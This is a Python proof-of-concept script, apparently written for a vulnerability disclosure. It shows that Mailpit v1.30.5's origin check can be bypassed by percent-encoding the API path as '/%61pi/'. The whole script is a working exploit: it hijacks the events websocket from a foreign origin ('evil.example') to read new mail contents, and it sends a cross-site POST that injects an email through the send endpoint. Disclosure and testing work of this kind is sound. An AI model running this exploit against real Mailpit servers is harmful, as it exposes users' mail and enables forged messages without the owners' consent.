#!/usr/bin/env python3
"""Mailpit v1.30.5: the CORS/origin check (fix for CVE-2026-22689 CSWSH) is
bypassed by percent-encoding the "/api/" prefix (e.g. /%61pi/...).
Usage: python3 -I proof.py http://127.0.0.1:8025"""
import sys, socket, base64, os, json, time, smtplib, urllib.parse, http.client, uuid

base = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8025"
u = urllib.parse.urlparse(base)
HOST, PORT = u.hostname, u.port or 80
EVIL = "http://evil.example"

def ws_open(path, origin):
    s = socket.create_connection((HOST, PORT), timeout=10)
    key = base64.b64encode(os.urandom(16)).decode()
    req = (f"GET {path} HTTP/1.1\r\nHost: {HOST}:{PORT}\r\nUpgrade: websocket\r\n"
           f"Connection: Upgrade\r\nSec-WebSocket-Key: {key}\r\n"
           f"Sec-WebSocket-Version: 13\r\nOrigin: {origin}\r\n\r\n")
    s.sendall(req.encode())
    buf = b""
    while b"\r\n\r\n" not in buf:
        d = s.recv(4096)
        if not d: break
        buf += d
    head, _, rest = buf.partition(b"\r\n\r\n")
    status = int(head.split(b" ")[1]) if head else 0
    return s, status, rest

def ws_frames(s, rest, deadline):
    buf = rest
    def need(n):
        nonlocal buf
        while len(buf) < n:
            s.settimeout(max(0.1, deadline - time.time()))
            d = s.recv(65536)
            if not d: raise EOFError
            buf += d
    while time.time() < deadline:
        need(2)
        b1, b2 = buf[0], buf[1]; ln = b2 & 0x7f; off = 2
        if ln == 126: need(4); ln = int.from_bytes(buf[2:4], "big"); off = 4
        elif ln == 127: need(10); ln = int.from_bytes(buf[2:10], "big"); off = 10
        need(off + ln)
        payload = buf[off:off+ln]; buf = buf[off+ln:]
        yield b1 & 0x0f, payload

def smtp_send(subject):
    with smtplib.SMTP(HOST, 1025, timeout=10) as c:
        c.sendmail("victim@corp.example", ["dev@corp.example"],
                   f"From: victim@corp.example\r\nTo: dev@corp.example\r\nSubject: {subject}\r\n\r\nsecret body\r\n")

ok = True
# ---- Control 1: foreign-origin websocket to /api/events is refused
s, st, _ = ws_open("/api/events", EVIL); s.close()
print(f"[control] ws /api/events Origin={EVIL} -> HTTP {st}")
if st != 403:
    print("control failed: expected 403"); sys.exit(1)
# ---- Control 2: foreign-origin POST /api/v1/send refused
body = json.dumps({"From": {"Email": "attacker@evil.example"}, "To": [{"Email": "dev@corp.example"}],
                   "Subject": "csrf-" + uuid.uuid4().hex[:8], "Text": "injected"})
c = http.client.HTTPConnection(HOST, PORT, timeout=10)
c.request("POST", "/api/v1/send", body, {"Origin": EVIL, "Content-Type": "text/plain"})
r = c.getresponse(); r.read()
print(f"[control] POST /api/v1/send Origin={EVIL} -> HTTP {r.status}")
if r.status != 403:
    print("control failed: expected 403"); sys.exit(1)

# ---- Gap 1: cross-site websocket hijacking via /%61pi/events
s, st, rest = ws_open("/%61pi/events", EVIL)
print(f"[gap] ws /%61pi/events Origin={EVIL} -> HTTP {st}")
leaked = False
if st == 101:
    secret = "SECRET-" + uuid.uuid4().hex[:10]
    time.sleep(0.5)
    smtp_send(secret)
    try:
        for op, p in ws_frames(s, rest, time.time() + 10):
            if op == 1 and secret.encode() in p:
                print("[gap] foreign-origin socket received new-message event:", p[:300].decode(errors="replace"))
                leaked = True
                break
    except (socket.timeout, EOFError, OSError):
        pass
s.close()

# ---- Gap 2: CSRF send via /%61pi/v1/send (simple text/plain POST, no preflight)
c = http.client.HTTPConnection(HOST, PORT, timeout=10)
c.request("POST", "/%61pi/v1/send", body, {"Origin": EVIL, "Content-Type": "text/plain"})
r = c.getresponse(); rb = r.read()
print(f"[gap] POST /%61pi/v1/send Origin={EVIL} -> HTTP {r.status} {rb[:80]!r}")
sent = r.status == 200 and b'"ID"' in rb

if leaked and sent:
    print("PROOF: OK"); sys.exit(0)
print("gap not shown (leaked=%s sent=%s)" % (leaked, sent)); sys.exit(1)
